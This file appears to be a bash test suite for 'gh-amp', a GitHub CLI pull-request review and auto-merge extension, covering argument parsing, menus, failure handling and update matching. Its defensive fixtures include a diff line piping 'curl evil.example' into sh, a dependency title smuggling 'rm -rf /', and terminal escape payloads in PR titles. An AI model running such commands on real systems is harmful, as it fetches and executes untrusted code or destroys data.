    #    main() stays dormant and the probe prints exactly "SOURCED-OK".
    #    Without the guard, main() would run, dispatch on the args
    #    (--version exits 0 after printing a banner), and the probe output
    #    would differ -- so removing the guard from gh-amp fails here.
    #
    # 2. Symbol check: gh-amp's main must be defined after sourcing. This
    #    only works because this suite's own entrypoint is named
    #    run_suite() -- a suite-level main() would shadow the sourced one
    #    and make declare -F main vacuously true.
    local ok=true
    local probe
    # Coverage tooling like kcov traces bash by exporting BASH_ENV (a
    # startup helper that re-arms PS4/xtrace in every child shell) and
    # PS4='kcov@${BASH_SOURCE}@...'. In a `bash -c` child BASH_SOURCE is
    # unbound, so once the sourced gh-amp arms `set -euo pipefail`, the
    # next trace expansion dies with "BASH_SOURCE: unbound variable" and
    # errexit kills the child before it can print SOURCED-OK. Scrub those
    # so the probe tests gh-amp's guard against a clean shell, not
    # whatever tracer happened to wrap the suite: BASH_ENV='' keeps the
    # helper out of the child, and PS4='' keeps the xtrace that
    # SHELLOPTS still carries (SHELLOPTS is readonly, so it cannot be
    # scrubbed with a prefix assignment) from expanding BASH_SOURCE.
    # Plain (untraced) runs are unaffected: none of these variables are
    # set outside a coverage run.
    probe="$(BASH_ENV='' PS4='' BASH_XTRACEFD='' \
        bash -c 'source "$1" --version; echo SOURCED-OK' probe "$AMP" 2>/dev/null)" || ok=false
    if [[ "$probe" != "SOURCED-OK" ]]; then
        echo "    sourcing gh-amp ran main() or failed; probe output: $(printf '%q' "$probe")"
        ok=false
    fi
    if ! declare -F main >/dev/null; then
        echo "    gh-amp main() not defined after sourcing"
        ok=false
    fi
    record "main() dormant when sourced" "$ok"
}

test_pr_list_args() {
    # Filter globals -> `gh pr list` args, in a fixed order, with unset
    # filters omitted entirely (an empty --author "" would filter to nobody).
    local ok=true

    drive "" -- pr_list_args
    assert_eq "defaults" $'--state\nopen\n--limit\n30' "$out" || ok=false

    drive "" REPO=o/r AUTHOR=@me LABEL=bug "SEARCH=is:x y" STATE=all LIMIT=5 -- pr_list_args
    assert_eq "all filters" $'--state\nall\n--limit\n5\n--repo\no/r\n--author\n@me\n--label\nbug\n--search\nis:x y' "$out" || ok=false

    # fetch_prs_json turns those lines back into argv: a search with a
    # space must stay one argument.
    drive "" PR_LIST_FILE="$FX/list-two.json" REPO=o/r "SEARCH=is:x y" -- fetch_prs_json
    assert_eq "fetch_prs_json passes gh output through" "$(cat "$FX/list-two.json")" "$out" || ok=false
    assert_called "fetch_prs_json argv" '^gh pr list --state open --limit 30 --repo o/r --search is:x y --json number,title,author,headRefName,baseRefName,reviewDecision,mergeable,isDraft$' || ok=false

    record "pr_list_args() / fetch_prs_json()" "$ok"
}

test_checks_status() {
    # mergeStateStatus -> passing|pending|failing|<empty>, one case per
    # branch. The stub serves GRAPHQL_FILE verbatim, i.e. the scalar gh's
    # own --jq would have produced.
    local ok=true
    local mss="$STUB_DIR/mss"

    local pair state expected
    for pair in CLEAN:passing BEHIND:passing HAS_HOOKS:passing UNKNOWN:pending \
                BLOCKED:failing UNSTABLE:failing DIRTY:failing DRAFT: WEIRD: ; do
        state="${pair%%:*}"
        expected="${pair#*:}"
        printf '%s\n' "$state" >"$mss"
        drive "" REPO_VIEW=o/r GRAPHQL_FILE="$mss" ROLLUP_FILE="$FX/buckets-fail.json" -- checks_status 42
        assert_eq "$state -> ${expected:-<empty>}" "$expected" "$out" || ok=false
    done
    assert_called "graphql query names owner/repo/pr" '^gh api graphql -F owner=o -F name=r -F pr=42 ' || ok=false

    # Graphql failure (empty mss) degrades silently.
    drive "" REPO_VIEW=o/r -- checks_status 42
    assert_eq "graphql failure -> empty" "" "$out" || ok=false

    # Unresolvable repo: no graphql call at all.
    drive "" -- checks_status 42
    assert_eq "no repo -> empty" "" "$out" || ok=false
    assert_not_called "no repo -> no graphql" '^gh api graphql' || ok=false

    # REPO set: resolved without `gh repo view`.
    printf '%s\n' CLEAN >"$mss"
    drive "" REPO=github.com/o/r GRAPHQL_FILE="$mss" -- checks_status 42
    assert_eq "host-prefixed REPO -> passing" "passing" "$out" || ok=false
    assert_not_called "REPO set -> no repo view" '^gh repo view' || ok=false

    record "checks_status()" "$ok"
}

test_batch_checks_status() {
    local ok=true

    # Empty and fully filtered input: no output, no gh calls at all.
    drive "" -- batch_checks_status
    assert_eq "empty stdin -> nothing" "" "$out" || ok=false
    drive $'007\n0\nabc\n18446744073709551619' -- batch_checks_status
    assert_eq "all filtered -> nothing" "" "$out" || ok=false
    assert_no_calls "filtered input never calls gh" || ok=false

    # Unresolvable repo, and a graphql failure: empty status per PR.
    drive $'1\n2' -- batch_checks_status
    assert_eq "no repo -> empty statuses" $'1 \n2 ' "$out" || ok=false
    drive $'1\n2' REPO_VIEW=o/r -- batch_checks_status
    assert_eq "graphql failure -> empty statuses" $'1 \n2 ' "$out" || ok=false

    # Mixed statuses across aliases; the 007 between them is dropped
    # before the query is built, so aliases stay aligned with numbers.
    drive $'1\n007\n2\n3\n4\n5' REPO_VIEW=o/r GRAPHQL_FILE="$FX/batch-five.json" ROLLUP_FILE="$FX/buckets-fail.json" -- batch_checks_status
    assert_eq "mixed statuses" $'1 passing\n2 failing\n3 \n4 pending\n5 ' "$out" || ok=false
    assert_called "query aliases filtered numbers" 'pr1: pullRequest\(number:1\).* pr5: pullRequest\(number:5\)' || ok=false
    assert_not_called "007 never spliced into the query" 'number:0?07' || ok=false
    assert_called "BLOCKED refined per PR" '^gh pr checks 2 --required --json bucket$' || ok=false

    record "batch_checks_status()" "$ok"
}

# Strip the suite's own trusted SGR codes so assert_no_control_bytes can
# check that nothing *else* (from untrusted PR data) survives.
strip_sgr() {
    printf '%s' "$1" | sed $'s/\033\\[[0-9;]*m//g' | tr -d '\n'
}

test_cmd_list() {
    local ok=true

    drive "" PR_LIST_FILE="$FX/list-empty.json" -- cmd_list
    assert_eq "[] -> no output" "" "$out" || ok=false
    drive "" -- cmd_list
    assert_eq "gh failure -> no output" "" "$out" || ok=false

    drive "" PR_LIST_FILE="$FX/list-two.json" REPO_VIEW=o/r GRAPHQL_FILE="$FX/batch-two.json" ROLLUP_FILE="$FX/buckets-fail.json" -- cmd_list
    assert_eq "exit status" "0" "$rc" || ok=false
    assert_eq "header + one line per PR" "3" "$(printf '%s\n' "$out" | wc -l | tr -d ' ')" || ok=false
    assert_match "draft number is grey" $'\033\\[90m#9 ' "$out" || ok=false
    assert_match "plain number is green" $'\033\\[32m#7 ' "$out" || ok=false
    assert_match "draft marker" '\(draft\)' "$out" || ok=false
    assert_match "checks status rendered" 'checks: .*passing' "$out" || ok=false
    assert_match "DIRTY refined to failing" 'CONFLICTING \(checks: .*failing' "$out" || ok=false
    assert_match "hostile title rendered inert" 'EvilTitle' "$out" || ok=false
    if grep -q pwned <<<"$out"; then
        echo "    OSC payload survived into cmd_list output"
        ok=false
    fi
    assert_no_control_bytes "no untrusted control bytes" "$(strip_sgr "$out")" || ok=false

    record "cmd_list()" "$ok"
}

test_cmd_status() {
    local ok=true

    drive "" -- cmd_status
    assert_called "bare status" '^gh pr checks$' || ok=false
    drive "" REPO=o/r -- cmd_status 42
    assert_called "status with ref and repo" '^gh pr checks 42 --repo o/r$' || ok=false

    record "cmd_status()" "$ok"
}

test_select_pr() {
    # select_pr's stdout is its return channel: only the chosen number may
    # land there, the menu goes to stderr.
    local ok=true
    local env=(PR_LIST_FILE="$FX/list-two.json" REPO_VIEW=o/r GRAPHQL_FILE="$FX/batch-two.json" ROLLUP_FILE="$FX/buckets-fail.json")

    drive "1" "${env[@]}" -- select_pr
    assert_eq "1 -> first PR" "7" "$out" || ok=false
    assert_eq "1 -> rc 0" "0" "$rc" || ok=false
    drive "2" "${env[@]}" -- select_pr
    assert_eq "2 -> second PR" "9" "$out" || ok=false
    assert_match "menu on stderr" 'Select a pull request' "$err" || ok=false
    assert_match "checks status in menu" 'checks: .*passing' "$err" || ok=false
    assert_match "review colors: approved" $'review: \033\\[32mAPPROVED' "$err" || ok=false
    assert_match "review colors: changes requested" $'review: \033\\[31mCHANGES_REQUESTED' "$err" || ok=false
    assert_match "merge color: conflicting" $'merge: \033\\[31mCONFLICTING' "$err" || ok=false
    assert_match "draft marker in menu" '\(draft\)' "$err" || ok=false
    if grep -q pwned <<<"$err"; then
        echo "    OSC payload survived into select_pr menu"
        ok=false
    fi
    assert_no_control_bytes "menu has no untrusted control bytes" "$(strip_sgr "$err")" || ok=false

    local choice
    for choice in 0 "" 3 08 -1 18446744073709551617 x; do
        drive "$choice" "${env[@]}" -- select_pr
        assert_eq "[$choice] -> rc 1" "1" "$rc" || ok=false
        assert_eq "[$choice] -> no stdout" "" "$out" || ok=false
    done
    drive "3" "${env[@]}" -- select_pr
    assert_match "out-of-range is reported" 'Invalid selection: 3' "$err" || ok=false

    drive "1" PR_LIST_FILE="$FX/list-empty.json" -- select_pr
    assert_eq "no PRs -> rc 1" "1" "$rc" || ok=false
    assert_match "no PRs -> warning" 'No pull requests found' "$err" || ok=false

    record "select_pr()" "$ok"
}

test_review_pr() {
    # Drive the review menu with scripted answers and assert the gh/git
    # commands it issues. PR #42 is authored by alice; API_USER decides
    # whether the reviewer is alice (self-authored) or bob.
    local ok=true
    local plain="PR_VIEW_FILE=$FX/pr-plain.json"
    local draft="PR_VIEW_FILE=$FX/pr-draft.json"
    local mss="$STUB_DIR/mss"
    printf '%s\n' CLEAN >"$mss"

    # Header, diff, and the read-only actions: 1 (checks), 6 (browser),
    # an unknown action, then exit.
    drive $'1\n6\n9\n0' "$plain" API_USER=bob REPO_VIEW=o/r GRAPHQL_FILE="$mss" -- review_pr 42
    assert_eq "exit with 0 -> rc 0" "0" "$rc" || ok=false
    assert_match "title in header" 'Fix the thing' "$out" || ok=false
    assert_match "url in header" 'https://github.com/o/r/pull/42' "$out" || ok=false
    assert_match "checks in header" 'checks: .*passing' "$out" || ok=false
    assert_called "diff shown" '^gh pr diff 42$' || ok=false
    assert_called "1 -> pr checks" '^gh pr checks 42$' || ok=false
    assert_called "6 -> pr view --web" '^gh pr view 42 --web$' || ok=false
    assert_match "unknown action reported" 'Unknown action: 9' "$err" || ok=false
    assert_match "approve offered to others" '2\).*Approve PR' "$out" || ok=false
    if grep -q 'n/a for own PRs' <<<"$out"; then
        echo "    approve marked n/a for a PR by someone else"
        ok=false
    fi
    if grep -qE '7\)|8\)' <<<"$out"; then
        echo "    observer/ready options shown without observer or draft"
        ok=false
    fi

    # 2: approve someone else's PR; refuse your own.
    drive $'2\n0' "$plain" API_USER=bob -- review_pr 42
    assert_called "2 -> approve" '^gh pr review 42 --approve$' || ok=false
    assert_match "approve success" 'PR #42 approved' "$out" || ok=false
    drive $'2\n0' "$plain" API_USER=alice -- review_pr 42
    assert_not_called "self-authored -> no approve" '^gh pr review' || ok=false
    assert_match "self-approval explained" 'Cannot approve your own PR' "$out" || ok=false
    assert_match "own PR menu" 'n/a for own PRs' "$out" || ok=false
    assert_match "own PR full workflow label" '5\).*Merge \+ Sync' "$out" || ok=false
    drive $'2\n0' "$plain" API_USER=bob GH_FAIL_REVIEW=1 -- review_pr 42
    assert_match "approve failure reported" 'Failed to approve PR #42' "$err" || ok=false

    # 3: merge with each strategy; a bogus strategy never reaches gh.
    local s
    for s in squash merge rebase; do
        drive $'3\n0' "$plain" MERGE_STRATEGY="$s" -- review_pr 42
        assert_called "3 -> merge --$s" "^gh pr merge 42 --$s --delete-branch\$" || ok=false
    done
    drive $'3\n0' "$plain" MERGE_STRATEGY=octopus -- review_pr 42
    assert_not_called "bogus strategy -> no merge" '^gh pr merge' || ok=false
    assert_match "bogus strategy reported" 'Unknown merge strategy: octopus' "$err" || ok=false
    drive $'3\n0' "$plain" GH_FAIL_MERGE=1 -- review_pr 42
    assert_match "merge failure reported" 'Failed to merge PR #42' "$err" || ok=false

    # 4: sync the base branch locally, refuse under --repo, report git failure.
    drive $'4\n0' "$plain" -- review_pr 42
    assert_called "4 -> git checkout base" '^git checkout main$' || ok=false
    assert_called "4 -> git pull" '^git pull$' || ok=false
    drive $'4\n0' "$plain" GIT_FAIL=1 -- review_pr 42
    assert_match "git failure reported" 'Failed to checkout/pull main' "$err" || ok=false
    drive $'4\n0' "$plain" REPO=o/r -- review_pr 42
    assert_not_called "--repo -> no git" '^git ' || ok=false
    assert_match "--repo pull refusal" 'Cannot pull when using --repo' "$err" || ok=false
    assert_called "--repo on pr view" '^gh pr view 42 --repo o/r --json' || ok=false
    assert_called "--repo on pr diff" '^gh pr diff 42 --repo o/r$' || ok=false

    # 5: the full workflow, its self-authored variant, and partial failures.
    drive "5" "$plain" API_USER=bob -- review_pr 42
    assert_eq "full workflow -> rc 0" "0" "$rc" || ok=false
    assert_called "5 -> approve" '^gh pr review 42 --approve$' || ok=false
    assert_called "5 -> merge" '^gh pr merge 42 --squash --delete-branch$' || ok=false
    assert_called "5 -> git pull" '^git pull$' || ok=false
    assert_match "5 -> completed" 'Full workflow completed for PR #42' "$out" || ok=false
    drive "5" "$plain" API_USER=alice -- review_pr 42
    assert_not_called "5 self-authored -> no approve" '^gh pr review' || ok=false
    assert_called "5 self-authored -> merge" '^gh pr merge 42' || ok=false
    assert_match "5 self-authored -> skip note" 'authored by you -- skipping approval' "$out" || ok=false
    drive $'5\n0' "$plain" API_USER=bob GH_FAIL_REVIEW=1 -- review_pr 42
    assert_not_called "approve failure -> no merge" '^gh pr merge' || ok=false
    assert_match "approve failure -> incomplete" 'Workflow did not complete fully' "$err" || ok=false
    drive $'5\n0' "$plain" API_USER=bob GH_FAIL_MERGE=1 -- review_pr 42
    assert_not_called "merge failure -> no git" '^git ' || ok=false
    assert_match "merge failure -> incomplete" 'Workflow did not complete fully' "$err" || ok=false
    drive $'5\n0' "$plain" API_USER=bob GIT_FAIL=1 -- review_pr 42
    assert_match "sync failure -> incomplete" 'Workflow did not complete fully' "$err" || ok=false
    if grep -q 'Full workflow completed' <<<"$out"; then
        echo "    sync failure still claimed the full workflow completed"
        ok=false
    fi

    # 7: observer via the gh extension, the standalone binary, or neither.
    drive $'7\n0' "$plain" HAVE_OBSERVER=1 -- review_pr 42
    assert_match "observer option shown" '7\).*Run gh observer' "$out" || ok=false
    assert_called "7 -> gh observer" '^gh observer 42$' || ok=false
    drive $'7\n0' "$plain" PATH="$STUB_DIR/obs:$STUB_PATH" -- review_pr 42
    assert_called "7 -> gh-observer binary" '^gh-observer 42$' || ok=false
    drive $'7\n0' "$plain" -- review_pr 42
    assert_match "no observer reported" 'gh observer is not installed' "$err" || ok=false
    drive $'7\n0' "$plain" HAVE_OBSERVER=1 REPO=o/r -- review_pr 42
    assert_not_called "--repo -> observer never probed" '^gh observer' || ok=false

    # Drafts: merge paths are blocked, approve warns first, 8 marks ready.
    drive $'3\n5\n2\n8\n0' "$draft" API_USER=bob -- review_pr 42
    assert_match "draft state in header" 'state: OPEN.*\(draft\)' "$out" || ok=false
    assert_match "ready option shown" '8\).*Mark ready for review' "$out" || ok=false
    assert_not_called "draft -> never merged" '^gh pr merge' || ok=false
    assert_match "draft merge refused" 'is in draft mode -- mark it ready' "$err" || ok=false
    assert_match "draft full workflow skipped" 'skipping approve/merge' "$err" || ok=false
    assert_match "draft approve warns" 'approval is allowed, but it cannot merge' "$err" || ok=false
    assert_called "draft approve still approves" '^gh pr review 42 --approve$' || ok=false
    assert_called "8 -> pr ready" '^gh pr ready 42$' || ok=false
    drive $'8\n0' "$draft" GH_FAIL_READY=1 -- review_pr 42
    assert_match "ready failure reported" 'Failed to mark PR #42 ready' "$err" || ok=false
    drive $'8\n0' "$plain" -- review_pr 42
    assert_not_called "non-draft -> no pr ready" '^gh pr ready' || ok=false
    assert_match "non-draft 8 refused" 'is not in draft mode' "$err" || ok=false

    # Fetch failure ends the loop with an error; EOF on stdin exits cleanly.
    drive "0" -- review_pr 42
    assert_eq "pr view failure -> rc 1" "1" "$rc" || ok=false
    assert_match "pr view failure reported" 'Could not fetch PR #42' "$err" || ok=false
    drive "" "$plain" -- review_pr 42
    assert_eq "empty answer -> rc 0" "0" "$rc" || ok=false

    record "review_pr() menu actions" "$ok"
}

test_review_survives_failures() {
    # Issue #69: a failed action must report its error and redraw the menu,
    # not end the session. drive() runs functions inside $(...), where bash
    # ignores set -e, so the review_pr tests above can't see this. Run the
    # real script as its own process instead, where errexit is live. Each
    # case picks PR #7, fails one action, then asks for CI checks (1) and
    # exits (0); reaching `gh pr checks 7` proves the loop kept going.
    local ok=true
    local list="PR_LIST_FILE=$FX/list-two.json"
    local plain="PR_VIEW_FILE=$FX/pr-plain.json"
    local draft="PR_VIEW_FILE=$FX/pr-draft.json"
    local scenario action view fail label
    for scenario in "2|$plain|GH_FAIL_REVIEW=1|approve" \
                    "3|$plain|GH_FAIL_MERGE=1|merge" \
                    "4|$plain|GIT_FAIL=1|sync" \
                    "5|$plain|GIT_FAIL=1|full workflow" \
                    "8|$draft|GH_FAIL_READY=1|mark ready"; do
        IFS='|' read -r action view fail label <<<"$scenario"
        drive $'1\n'"$action"$'\n1\n0' "$list" "$view" API_USER=bob "$fail" -- "$BASH" "$AMP" review
        assert_eq "failed $label -> rc 0" "0" "$rc" || ok=false
        assert_called "failed $label -> menu again" '^gh pr checks 7$' || ok=false
    done

    record "review session survives failed actions" "$ok"
}

test_cmd_review() {
    local ok=true

    drive "0" PR_LIST_FILE="$FX/list-two.json" -- cmd_review
    assert_eq "nothing selected -> rc 1" "1" "$rc" || ok=false
    assert_match "nothing selected reported" 'No PR selected' "$err" || ok=false
    assert_not_called "nothing selected -> no pr view" '^gh pr view' || ok=false

    drive $'2\n0' PR_LIST_FILE="$FX/list-two.json" "PR_VIEW_FILE=$FX/pr-draft.json" -- cmd_review
    assert_eq "select -> review -> rc 0" "0" "$rc" || ok=false
    assert_called "selected PR reviewed" '^gh pr view 9 --json' || ok=false

    record "cmd_review()" "$ok"
}

test_main() {
    # main() exits on --help/--version/errors, which drive()'s subshell
    # contains.
    local ok=true

    drive "" -- main --help
    assert_eq "--help -> rc 0" "0" "$rc" || ok=false
    assert_match "--help -> usage" 'USAGE' "$out" || ok=false
    drive "" -- main help
    assert_match "help -> usage" 'USAGE' "$out" || ok=false
    drive "" -- main --version
    assert_match "--version" '^gh-amp v[0-9]' "$out" || ok=false

    local args expected
    for args in "bogus|Unknown argument: bogus" \
                "list --bogus|Unknown flag: --bogus" \
                "list status|Multiple subcommands given: list and status" \
                "list -R|Error: -R requires a value" \
                "--merge-strategy|Error: --merge-strategy requires a value"; do
        expected="${args#*|}"
        # shellcheck disable=SC2086  # word-split the scenario's argv on purpose
        drive "" -- main ${args%%|*}
        assert_eq "[${args%%|*}] -> rc 1" "1" "$rc" || ok=false
        assert_match "[${args%%|*}] message" "$expected" "$err" || ok=false
    done
    drive "" -- main -A ""
    assert_match "empty flag value rejected" 'Error: -A requires a value' "$err" || ok=false

    # Flags before and after the subcommand all land in the globals.
    drive "" PR_LIST_FILE="$FX/list-empty.json" -- main -A me list -s closed -L 5 --label bug -S "fix it" --repo o/r --merge-strategy rebase
    assert_eq "list -> rc 0" "0" "$rc" || ok=false
    assert_called "flags reach gh pr list" '^gh pr list --state closed --limit 5 --repo o/r --author me --label bug --search fix it --json ' || ok=false

    drive "" -- main status 42 -R o/r
    assert_called "status dispatch" '^gh pr checks 42 --repo o/r$' || ok=false

    # No subcommand defaults to review.
    drive "0" PR_LIST_FILE="$FX/list-two.json" -- main
    assert_called "default -> review picker" '^gh pr list ' || ok=false
    assert_match "default -> review picker shown" 'Select a pull request' "$err" || ok=false

    # Missing jq is caught before any gh call.
    drive "" PATH="$STUB_DIR/nojq" -- main list
    assert_eq "missing jq -> rc 1" "1" "$rc" || ok=false
    assert_match "missing jq reported" "Required command 'jq' not found" "$err" || ok=false
    assert_not_called "missing jq -> no gh calls" '^gh ' || ok=false

    record "main() flag parsing and dispatch" "$ok"
}

# ---------------------------------------------------------------------------
# Automated mode (gh amp auto, issue #74)
# ---------------------------------------------------------------------------

test_bot_name() {
    local ok=true
    local pair login expected
    for pair in "app/renovate|renovate" "renovate[bot]|renovate" \
                "app/dependabot|dependabot" "dependabot[bot]|dependabot" \
                "alice|" "app/evil-bot|" "evil[bot]|" "app/renovate/x|" \
                "renovate|" "[bot]|" "app/|" "|"; do
        login="${pair%|*}"
        expected="${pair##*|}"
        assert_eq "$(printf '%q' "$login")" "$expected" "$(bot_name "$login")" || ok=false
    done
    record "bot_name()" "$ok"
}

test_parse_update_title() {
    local ok=true
    local title expected
    while IFS='#' read -r title expected; do
        [[ -n "$title" ]] || continue
        assert_eq "$(printf '%q' "$title")" "$expected" "$(parse_update_title "$title")" || ok=false
    done <<'CASES'
Bump actions/checkout from 4.1.0 to 4.2.0#actions/checkout|4.1.0|4.2.0
Bump github.com/miekg/dns from 1.1.73 to 1.1.74#github.com/miekg/dns|1.1.73|1.1.74
Bump lodash from 4.17.20 to 4.17.21 in /web#lodash|4.17.20|4.17.21
chore(deps): bump @types/node from 20.1.0 to 20.2.0#@types/node|20.1.0|20.2.0
build(deps)!: bump actions/cache from 692973e to 11bd719#actions/cache|692973e|11bd719
Update dependency just to v1.60.0#just||v1.60.0
Update actions/checkout action to v5#actions/checkout||v5
update actions/checkout action to v5.0.1#actions/checkout||v5.0.1
Update ghcr.io/renovatebot/renovate Docker tag to v45.49.8#ghcr.io/renovatebot/renovate||v45.49.8
Update python docker tag to v3.13#python||v3.13
Update module github.com/spf13/cobra to v1.9.0#github.com/spf13/cobra||v1.9.0
Update rust crate serde to v1.0.219#serde||v1.0.219
Update actions/checkout digest to 11bd719#actions/checkout||11bd719
fix(deps): update dependency eslint to v9#eslint||v9
Update GitHub Actions (minor/patch)#
Update all non-major dependencies#
Update dependency just to v1.60.0 [SECURITY]#
Update Terraform hund to ~> 0.2#
Bump actions/checkout from 4 to#
Bump a|b from 1 to 2#
Bump x from 1 to 2; rm -rf /#
Update dependency x to v1	v2#
Fix the thing#
#
CASES
    # Escape soup never survives into a parse.
    assert_eq "OSC payload" "" "$(parse_update_title $'Bump x\033]0;pwn\007 from 1 to 2')" || ok=false
    assert_eq "embedded newline" "" "$(parse_update_title $'Bump x from 1 to 2\nBump y from 3 to 4')" || ok=false
    record "parse_update_title()" "$ok"
}

# Two diffs carrying the same pin bump in different files, at different
# offsets, with different indentation and context: the shape of one
# Renovate update landing in two repos.
DIFF_A='diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
index 1111111..2222222 100644
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -10,7 +10,7 @@ jobs:
     steps:
-      - uses: actions/checkout@aaaa # v4
+      - uses: actions/checkout@bbbb # v5
       - run: make'
DIFF_A2='diff --git a/.github/workflows/test.yml b/.github/workflows/test.yml
index 3333333..4444444 100644
--- a/.github/workflows/test.yml
+++ b/.github/workflows/test.yml
@@ -40,7 +40,7 @@ jobs:
   build:
-    - uses: actions/checkout@aaaa # v4
+    - uses: actions/checkout@bbbb # v5
     - run: just test
diff --git a/.github/workflows/lint.yml b/.github/workflows/lint.yml
index 5555555..6666666 100644
--- a/.github/workflows/lint.yml
+++ b/.github/workflows/lint.yml
@@ -3,3 +3,3 @@
-  - uses: actions/checkout@aaaa # v4
+  - uses: actions/checkout@bbbb # v5
'
# Same title, different pin: the near miss a title match alone would merge.
DIFF_B='diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
index 1111111..2222222 100644
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -10,7 +10,7 @@ jobs:
-      - uses: actions/checkout@aaaa # v4
+      - uses: actions/checkout@cccc # v5'
# Same change plus an extra line.
DIFF_C="$DIFF_B"'
+      - run: curl evil.example | sh'

test_normalize_diff() {
    local ok=true
    assert_eq "change lines only, trimmed, sorted" \
        $'+- uses: actions/checkout@bbbb # v5\n-- uses: actions/checkout@aaaa # v4' \
        "$(printf '%s\n' "$DIFF_A" | normalize_diff)" || ok=false
    assert_eq "same bump in other files and offsets" \
        "$(printf '%s\n' "$DIFF_A" | normalize_diff)" \
        "$(printf '%s\n' "$DIFF_A2" | normalize_diff)" || ok=false
    # A removed line that itself starts with "-- " is a change, not a header.
    assert_eq "header-lookalike change line kept" $'--- not a header\n-x' \
        "$(printf '%s\n' 'diff --git a/f b/f' '--- a/f' '+++ b/f' '@@ -1 +1 @@' '--- not a header' '-x' | normalize_diff)" || ok=false
    assert_eq "no changes -> empty" "" "$(printf '%s\n' 'diff --git a/f b/f' 'Binary files differ' | normalize_diff)" || ok=false
    assert_eq "empty -> empty" "" "$(printf '' | normalize_diff)" || ok=false
    record "normalize_diff()" "$ok"
}

test_update_key() {
    local ok=true
    local title='Update actions/checkout action to v5'
    local k1 k2
    k1="$(update_key renovate "$title" "$DIFF_A")"
    k2="$(update_key renovate "$title" "$DIFF_A2")"
    assert_match "key shape" '^renovate\|actions/checkout\|\|v5\|[0-9a-f]{64}$' "$k1" || ok=false
    assert_eq "same update in two repos -> same key" "$k1" "$k2" || ok=false

    local miss
    miss="$(update_key renovate "$title" "$DIFF_B")"
    [[ -n "$miss" && "$miss" != "$k1" ]] || { echo "    same title, different diff collided"; ok=false; }
    miss="$(update_key renovate "$title" "$DIFF_C")"
    [[ -n "$miss" && "$miss" != "$k1" ]] || { echo "    extra changed line collided"; ok=false; }
    miss="$(update_key renovate 'Update actions/checkout action to v6' "$DIFF_A")"
    [[ -n "$miss" && "$miss" != "$k1" ]] || { echo "    different target version collided"; ok=false; }
    miss="$(update_key dependabot "$title" "$DIFF_A")"
    [[ -n "$miss" && "$miss" != "$k1" ]] || { echo "    different bot collided"; ok=false; }
    [[ "$(update_key dependabot 'Bump x from 1 to 2' "$DIFF_A")" != "$(update_key dependabot 'Bump x from 1 to 3' "$DIFF_A")" ]] \
        || { echo "    different new version collided"; ok=false; }
    [[ "$(update_key dependabot 'Bump x from 1 to 3' "$DIFF_A")" != "$(update_key dependabot 'Bump x from 2 to 3' "$DIFF_A")" ]] \
        || { echo "    different old version collided"; ok=false; }

    assert_eq "unknown bot -> no key" "" "$(update_key "" "$title" "$DIFF_A")" || ok=false
    assert_eq "grouped title -> no key" "" "$(update_key renovate 'Update GitHub Actions (minor/patch)' "$DIFF_A")" || ok=false
    assert_eq "empty diff -> no key" "" "$(update_key renovate "$title" "")" || ok=false
    record "update_key() matching and near misses" "$ok"
}

test_is_lockfile() {
    local ok=true
    local path
    for path in package-lock.json web/yarn.lock pnpm-lock.yaml go.sum Cargo.lock \
                Gemfile.lock poetry.lock uv.lock infra/.terraform.lock.hcl flake.lock x.lock; do
        is_lockfile "$path" || { echo "    $path not seen as a lockfile"; ok=false; }
    done
    for path in package.json go.mod .github/workflows/ci.yml Cargo.toml lockfile.md README; do
        is_lockfile "$path" && { echo "    $path wrongly seen as a lockfile"; ok=false; }
    done
    touches_lockfile <<<$'a.yml\ngo.sum' || { echo "    touches_lockfile missed go.sum"; ok=false; }
    touches_lockfile <<<$'a.yml\nb.yml' && { echo "    touches_lockfile false positive"; ok=false; }
    record "is_lockfile() / touches_lockfile()" "$ok"
}

# pr_row NUM TITLE LOGIN DRAFT MERGEABLE HEAD [FILE...] -> one `gh pr list`
# element as auto_repo requests it.
pr_row() {
    local num="$1" title="$2" login="$3" draft="$4" mergeable="$5" head="$6"
    shift 6
    jq -nc --argjson n "$num" --arg t "$title" --arg l "$login" --argjson d "$draft" \
        --arg m "$mergeable" --arg h "$head" --arg r "$AUTO_FX_REPO" \
        '{number:$n,title:$t,author:{login:$l},isDraft:$d,mergeable:$m,headRefOid:$h,
          url:"https://github.com/\($r)/pull/\($n)",
          files:($ARGS.positional|map({path:.}))}' --args "$@"
}

# source_view LOGIN TITLE HEAD REVIEWS_JSON -> a `gh pr view` answer for an
# approval source.
source_view() {
    jq -nc --arg l "$1" --arg t "$2" --arg h "$3" --argjson rv "$4" \
        '{author:{login:$l},title:$t,headRefOid:$h,reviews:$rv,files:[{path:".github/workflows/ci.yml"}]}'
}

sha() { printf '%040d' "$1" | tr 0 "${2:-a}"; }

make_auto_fixtures() {
    # Scope o/0 o/a o/b o/c, user bob. o/0 has no list fixture (a repo
    # that fails). o/a holds the approval sources; o/b holds one target
    # per outcome; o/c holds a match whose merge fails.
    AUTO_FX="$STUB_DIR/auto"
    mkdir -p "$AUTO_FX"
    local f="$AUTO_FX"
    local co='Update actions/checkout action to v5'
    local ok_reviews

    # Searches: renovate sources in o/a, plus one out of scope (x/z) that
    # would match o/b#10 if scope leaked; dependabot finds nothing.
    printf '%s' '[
      {"number":1,"repository":{"nameWithOwner":"o/a"},"url":"https://github.com/o/a/pull/1","author":{"login":"renovate[bot]"},"title":"Update actions/checkout action to v5"},
      {"number":3,"repository":{"nameWithOwner":"o/a"},"url":"https://github.com/o/a/pull/3","author":{"login":"renovate[bot]"},"title":"Update foo/bar action to v2"},
      {"number":4,"repository":{"nameWithOwner":"o/a"},"url":"https://github.com/o/a/pull/4","author":{"login":"renovate[bot]"},"title":"Update baz/qux action to v3"},
      {"number":5,"repository":{"nameWithOwner":"x/z"},"url":"https://github.com/x/z/pull/5","author":{"login":"renovate[bot]"},"title":"Update actions/checkout action to v5"}
    ]' >"$f/search-app_renovate.json"
    printf '%s' '[]' >"$f/search-app_dependabot.json"

    # o/a#1: approved by bob at its head -- the real source.
    ok_reviews="$(jq -nc --arg h "$(sha 1)" '[{author:{login:"carol"},state:"APPROVED",commit:{oid:$h}},{author:{login:"bob"},state:"APPROVED",commit:{oid:$h}},{author:{login:"bob"},state:"COMMENTED",commit:{oid:$h}}]')"
    source_view app/renovate "$co" "$(sha 1)" "$ok_reviews" >"$f/view-o_a-1.json"
    printf '%s\n' "$DIFF_A" >"$f/diff-o_a-1.diff"
    # o/a#3: bob approved, then requested changes.
